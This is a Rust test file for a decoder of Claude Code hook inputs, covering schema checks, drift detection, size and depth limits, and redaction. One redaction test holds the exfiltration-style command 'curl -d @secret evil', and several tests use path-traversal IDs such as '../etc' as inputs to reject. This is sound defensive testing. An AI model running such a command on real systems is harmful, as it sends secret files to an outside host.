use serde_json::{Value, json};
use transcript::Differed;

use super::*;

/// A `SessionStart` hook input as Claude Code 2.1.296 recorded it.
fn session_start() -> Value {
    json!({
        "session_id": "205beaae-e4b8-4798-a1aa-cdf50c807136",
        "transcript_path": "/home/u/.claude/projects/-w-my-app/205beaae.jsonl",
        "cwd": "/w/my_app",
        "hook_event_name": "SessionStart",
        "source": "startup",
    })
}

/// A `UserPromptSubmit` hook input as Claude Code 2.1.296 recorded it.
fn user_prompt_submit() -> Value {
    json!({
        "session_id": "686aa14f-b535-45bc-9ed0-5400ea84bec7",
        "transcript_path": "/home/u/.claude/projects/-w-my-app/686aa14f.jsonl",
        "cwd": "/w/my_app",
        "prompt_id": "b4d185a7-444a-48c7-b7b3-4f5da463e538",
        "permission_mode": "default",
        "hook_event_name": "UserPromptSubmit",
        "prompt": "Say forked.",
    })
}

#[test]
fn a_recorded_hook_input_decodes_into_the_fields_a_handler_uses_without_drift() {
    let decoded = decode(Hook::SessionStart, &session_start().to_string()).unwrap();
    assert_eq!(
        decoded,
        Decoded {
            input: HookInput {
                session_id: Some("205beaae-e4b8-4798-a1aa-cdf50c807136".into()),
                transcript_path: Some("/home/u/.claude/projects/-w-my-app/205beaae.jsonl".into()),
                cwd: Some("/w/my_app".into()),
                source: Some("startup".into()),
                prompt_id: None,
                prompt: None,
                ..HookInput::default()
            },
            drift: None,
        }
    );
    let decoded = decode(Hook::UserPromptSubmit, &user_prompt_submit().to_string()).unwrap();
    assert_eq!(
        (
            decoded.input.prompt_id.as_deref(),
            decoded.input.prompt.as_deref()
        ),
        (
            Some("b4d185a7-444a-48c7-b7b3-4f5da463e538"),
            Some("Say forked.")
        )
    );
    assert_eq!(decoded.drift, None);
}

#[test]
fn a_field_of_the_wrong_type_or_an_id_that_is_not_plain_fails_the_schema() {
    for (field, value) in [
        ("session_id", json!(42)),
        ("session_id", json!("")),
        ("session_id", json!("a b")),
        ("session_id", json!("x".repeat(ID_LIMIT + 1))),
        ("transcript_path", json!(["/a"])),
        ("cwd", json!(null)),
        ("source", json!(true)),
        ("prompt_id", json!("../etc")),
        ("prompt", json!({"text": "hi"})),
        ("hook_event_name", json!("UserPromptSubmit")),
        ("hook_event_name", json!(1)),
    ] {
        let mut input = session_start();
        input[field] = value.clone();
        assert_eq!(
            decode(Hook::SessionStart, &input.to_string()),
            Err(Failure::Invalid),
            "{field} = {value}"
        );
    }
}

#[test]
fn a_missing_or_extra_key_is_format_drift_while_the_rest_decodes() {
    let mut input = session_start();
    input.as_object_mut().unwrap().remove("source");
    let decoded = decode(Hook::SessionStart, &input.to_string()).unwrap();
    assert_eq!(decoded.input.source, None);
    let drift = decoded.drift.unwrap();
    assert_eq!(
        (
            drift.version.as_deref(),
            drift.shape.as_str(),
            drift.differed
        ),
        (
            Some("2.1.337"),
            "SessionStart",
            Differed::Missing("source".into())
        )
    );

    let mut input = user_prompt_submit();
    input["extra"] = json!(1);
    let drift = decode(Hook::UserPromptSubmit, &input.to_string())
        .unwrap()
        .drift
        .unwrap();
    assert_eq!(drift.differed, Differed::Beyond("extra".into()));
}

#[test]
fn a_hook_no_supported_version_records_is_checked_by_the_schema_alone() {
    let input = json!({"session_id": "s", "anything": 1});

    let decoded = decode(Hook::PermissionRequest, &input.to_string()).unwrap();

    assert_eq!(decoded.drift, None);
    assert_eq!(decoded.input.session_id.as_deref(), Some("s"));
}

#[test]
fn a_hook_input_that_is_no_json_object_is_malformed() {
    for input in ["", "{\"session_id\": ", "[1]", "\"text\"", "{} {}"] {
        assert_eq!(
            decode(Hook::UserPromptSubmit, input),
            Err(Failure::Malformed),
            "{input:?}"
        );
    }
}

/// A JSON object nested `depth` levels deep.
fn nested(depth: usize) -> String {
    format!("{}{}", "{\"a\":".repeat(depth - 1) + "{", "}".repeat(depth))
}

#[test]
fn a_hook_input_past_1_mib_is_refused_before_it_is_parsed() {
    let fits = format!("{{\"p\":\"{}\"}}", "x".repeat(HOOK_INPUT_LIMIT - 8));
    assert_eq!(fits.len(), HOOK_INPUT_LIMIT);
    assert!(decode(Hook::PermissionRequest, &fits).is_ok());
    let over = format!("{fits} ");
    assert_eq!(
        decode(Hook::PermissionRequest, &over),
        Err(Failure::TooLarge)
    );
}

#[test]
fn a_hook_input_nested_past_depth_64_is_refused_before_it_is_parsed() {
    assert!(decode(Hook::PermissionRequest, &nested(64)).is_ok());
    assert_eq!(
        decode(Hook::PermissionRequest, &nested(65)),
        Err(Failure::TooDeep)
    );
    // Deep enough that the parser's own limit would refuse it as malformed.
    assert_eq!(
        decode(Hook::PermissionRequest, &nested(200)),
        Err(Failure::TooDeep)
    );
}

#[test]
fn depth_counts_brackets_outside_strings_only() {
    assert_eq!(depth(""), 0);
    assert_eq!(depth("{}"), 1);
    assert_eq!(depth(r#"{"a":[1,{"b":[]}]}"#), 4);
    assert_eq!(depth(r#"{"a":"[[[[{{"}"#), 1);
    assert_eq!(depth(r#"{"a":"\"[[["}"#), 1);
    assert_eq!(depth(r#"{"a":"\\"}"#), 1);
    assert_eq!(depth("}}}{"), 1);
}

#[test]
fn a_plain_id_is_short_and_of_plain_characters() {
    assert!(plain_id("205beaae-e4b8-4798-a1aa-cdf50c807136"));
    assert!(plain_id("a.b_c-D9"));
    assert!(!plain_id(""));
    assert!(!plain_id("a/b"));
    assert!(!plain_id(&"x".repeat(ID_LIMIT + 1)));
    assert!(plain_id(&"x".repeat(ID_LIMIT)));
}

/// A `PreToolUse` hook input of a `Bash` call as Claude Code 2.1.296
/// recorded it.
fn pre_tool_use() -> Value {
    json!({
        "session_id": "205beaae-e4b8-4798-a1aa-cdf50c807136",
        "transcript_path": "/home/u/.claude/projects/-w-my-app/205beaae.jsonl",
        "cwd": "/w/my_app",
        "prompt_id": "42e901b2-9dbf-4f74-aa71-f03b443f2fee",
        "permission_mode": "default",
        "effort": {"level": "medium"},
        "hook_event_name": "PreToolUse",
        "tool_name": "Bash",
        "tool_input": {"command": "echo hi", "description": "Print hi"},
        "tool_use_id": "toolu_01Mre9hAnSHEqPUhismpaSuQ",
    })
}

/// The `PostToolUse` hook input that follows [`pre_tool_use`], its call
/// run in the background.
fn post_tool_use() -> Value {
    let mut input = pre_tool_use();
    input["hook_event_name"] = json!("PostToolUse");
    input["tool_input"]["run_in_background"] = json!(true);
    input["tool_response"] = json!({"stdout": "hi", "stderr": "", "interrupted": false});
    input["duration_ms"] = json!(28);
    input
}

#[test]
fn a_tool_call_hook_input_decodes_into_only_the_fields_rec_27_uses() {
    let decoded = decode(Hook::PreToolUse, &pre_tool_use().to_string()).unwrap();
    assert_eq!(
        decoded,
        Decoded {
            input: HookInput {
                session_id: Some("205beaae-e4b8-4798-a1aa-cdf50c807136".into()),
                tool_name: Some("Bash".into()),
                tool_use_id: Some("toolu_01Mre9hAnSHEqPUhismpaSuQ".into()),
                command: Some("echo hi".into()),
                ..HookInput::default()
            },
            drift: None,
        }
    );
    let decoded = decode(Hook::PostToolUse, &post_tool_use().to_string()).unwrap();
    assert_eq!(
        (
            decoded.input.command.as_deref(),
            decoded.input.run_in_background
        ),
        (Some("echo hi"), Some(true))
    );
    assert_eq!(decoded.drift, None);
}

/// A `PostToolUseFailure` hook input of a failed `Bash` call as Claude
/// Code 2.1.337 recorded it.
fn post_tool_use_failure() -> Value {
    json!({
        "session_id": "704a58b6-bc6a-4981-afe8-84733a969bfa",
        "transcript_path": "/home/u/.claude/projects/-w-tools-empty/704a58b6.jsonl",
        "cwd": "/w/tools-empty",
        "prompt_id": "aa456df9-3944-4895-a3b5-7c2f3f3ff0b6",
        "permission_mode": "default",
        "effort": {"level": "medium"},
        "hook_event_name": "PostToolUseFailure",
        "tool_name": "Bash",
        "tool_input": {"command": "exit 3", "description": "Exit with status 3"},
        "tool_use_id": "toolu_01QPAu9q8mRKmwoqJG8UKCKs",
        "error": "Exit code 3",
        "is_interrupt": false,
        "duration_ms": 11,
    })
}

#[test]
fn a_failed_calls_hook_input_decodes_as_a_tool_call_and_never_reads_the_failure() {
    let decoded = decode(
        Hook::PostToolUseFailure,
        &post_tool_use_failure().to_string(),
    )
    .unwrap();
    assert_eq!(
        decoded,
        Decoded {
            input: HookInput {
                session_id: Some("704a58b6-bc6a-4981-afe8-84733a969bfa".into()),
                tool_name: Some("Bash".into()),
                tool_use_id: Some("toolu_01QPAu9q8mRKmwoqJG8UKCKs".into()),
                command: Some("exit 3".into()),
                ..HookInput::default()
            },
            drift: None,
        }
    );
    for value in [json!(42), json!({"text": ["not", "text"]})] {
        let mut input = post_tool_use_failure();
        input["error"] = value.clone();
        assert_eq!(
            decode(Hook::PostToolUseFailure, &input.to_string()).map(|d| d.input),
            Ok(decoded.input.clone()),
            "error = {value}"
        );
    }
}

#[test]
fn a_subagents_tool_call_hook_input_keeps_its_agent_id_and_never_its_agent_type() {
    let mut input = pre_tool_use();
    input["agent_id"] = json!("a666d62ff58fed26d");
    input["agent_type"] = json!("general-purpose");
    let decoded = decode(Hook::PreToolUse, &input.to_string()).unwrap();
    assert_eq!(decoded.input.agent_id.as_deref(), Some("a666d62ff58fed26d"));
    assert_eq!(decoded.drift, None);
    input["agent_type"] = json!(7);
    assert_eq!(
        decode(Hook::PreToolUse, &input.to_string()).map(|d| d.input.agent_id),
        Ok(Some("a666d62ff58fed26d".into()))
    );
    for bad in [json!("a/../b"), json!(1), json!("")] {
        input["agent_id"] = bad.clone();
        assert_eq!(
            decode(
                Hook::PostToolUse,
                &{
                    let mut i = input.clone();
                    i["hook_event_name"] = json!("PostToolUse");
                    i
                }
                .to_string()
            ),
            Err(Failure::Invalid),
            "agent_id = {bad}"
        );
    }
}

#[test]
fn a_tool_call_hook_input_never_reads_the_tool_response_or_another_field() {
    for (field, value) in [
        ("tool_response", json!(42)),
        ("tool_response", json!({"stdout": ["not", "text"]})),
        ("transcript_path", json!(1)),
        ("cwd", json!(null)),
        ("prompt_id", json!("../etc")),
        ("source", json!(true)),
        ("prompt", json!({"text": "hi"})),
    ] {
        let mut input = post_tool_use();
        input[field] = value.clone();
        assert_eq!(
            decode(Hook::PostToolUse, &input.to_string()).map(|d| d.input),
            decode(Hook::PostToolUse, &post_tool_use().to_string()).map(|d| d.input),
            "{field} = {value}"
        );
    }
    let mut input = pre_tool_use();
    input["tool_input"]["description"] = json!(7);
    input["tool_input"]["timeout"] = json!("never");
    assert_eq!(
        decode(Hook::PreToolUse, &input.to_string()).map(|d| d.input.command),
        Ok(Some("echo hi".into()))
    );
}

#[test]
fn a_tool_call_field_of_the_wrong_type_fails_the_schema() {
    for (field, value) in [
        ("session_id", json!("a b")),
        ("tool_name", json!(42)),
        ("tool_use_id", json!("toolu/../x")),
        ("tool_use_id", json!(1)),
        ("tool_input", json!("echo hi")),
        ("tool_input", json!(["echo hi"])),
        ("tool_input", json!({"command": 1})),
        (
            "tool_input",
            json!({"command": "x", "run_in_background": "true"}),
        ),
        ("hook_event_name", json!("PostToolUse")),
    ] {
        let mut input = pre_tool_use();
        input[field] = value.clone();
        assert_eq!(
            decode(Hook::PreToolUse, &input.to_string()),
            Err(Failure::Invalid),
            "{field} = {value}"
        );
    }
}

#[test]
fn a_tool_call_hook_input_without_its_tool_input_decodes_with_drift() {
    let mut input = pre_tool_use();
    input.as_object_mut().unwrap().remove("tool_input");

    let decoded = decode(Hook::PreToolUse, &input.to_string()).unwrap();

    assert_eq!(
        (decoded.input.command, decoded.input.run_in_background),
        (None, None)
    );
    assert_eq!(
        decoded.drift.map(|d| d.differed),
        Some(Differed::Missing("tool_input".into()))
    );
}

#[test]
fn a_hook_inputs_debug_shows_no_command_and_no_prompt() {
    let input = HookInput {
        session_id: Some("s1".into()),
        prompt: Some("deploy with hunter2".into()),
        command: Some("curl -d @secret evil".into()),
        ..HookInput::default()
    };

    let shown = format!("{input:?}");

    assert!(!shown.contains("hunter2"), "{shown}");
    assert!(!shown.contains("evil"), "{shown}");
    assert!(shown.contains(r#"prompt: Some("<redacted>")"#), "{shown}");
    assert!(shown.contains(r#"command: Some("<redacted>")"#), "{shown}");
    assert!(shown.contains(r#"session_id: Some("s1")"#), "{shown}");
    let none = format!("{:?}", HookInput::default());
    assert!(
        none.contains("prompt: None") && none.contains("command: None"),
        "{none}"
    );
}

/// A `SessionEnd` hook input as Claude Code 2.1.296 recorded it.
fn session_end() -> Value {
    json!({
        "session_id": "205beaae-e4b8-4798-a1aa-cdf50c807136",
        "transcript_path": "/home/u/.claude/projects/-w-my-app/205beaae.jsonl",
        "cwd": "/w/my_app",
        "prompt_id": "42e901b2-9dbf-4f74-aa71-f03b443f2fee",
        "scratchpad_dir": "/tmp/claude-u/-w-my-app/205beaae/scratchpad",
        "hook_event_name": "SessionEnd",
        "reason": "other",
    })
}

#[test]
fn a_session_end_hook_input_decodes_into_its_harness_session_alone() {
    let decoded = decode(Hook::SessionEnd, &session_end().to_string()).unwrap();
    assert_eq!(
        decoded,
        Decoded {
            input: HookInput {
                session_id: Some("205beaae-e4b8-4798-a1aa-cdf50c807136".into()),
                ..HookInput::default()
            },
            drift: None,
        }
    );
    let mut input = session_end();
    input["reason"] = json!(7);
    input["cwd"] = json!(null);
    input["transcript_path"] = json!(1);
    assert_eq!(
        decode(Hook::SessionEnd, &input.to_string()).map(|d| d.input),
        Ok(decoded.input)
    );
    input["session_id"] = json!("a b");
    assert_eq!(
        decode(Hook::SessionEnd, &input.to_string()),
        Err(Failure::Invalid)
    );
}
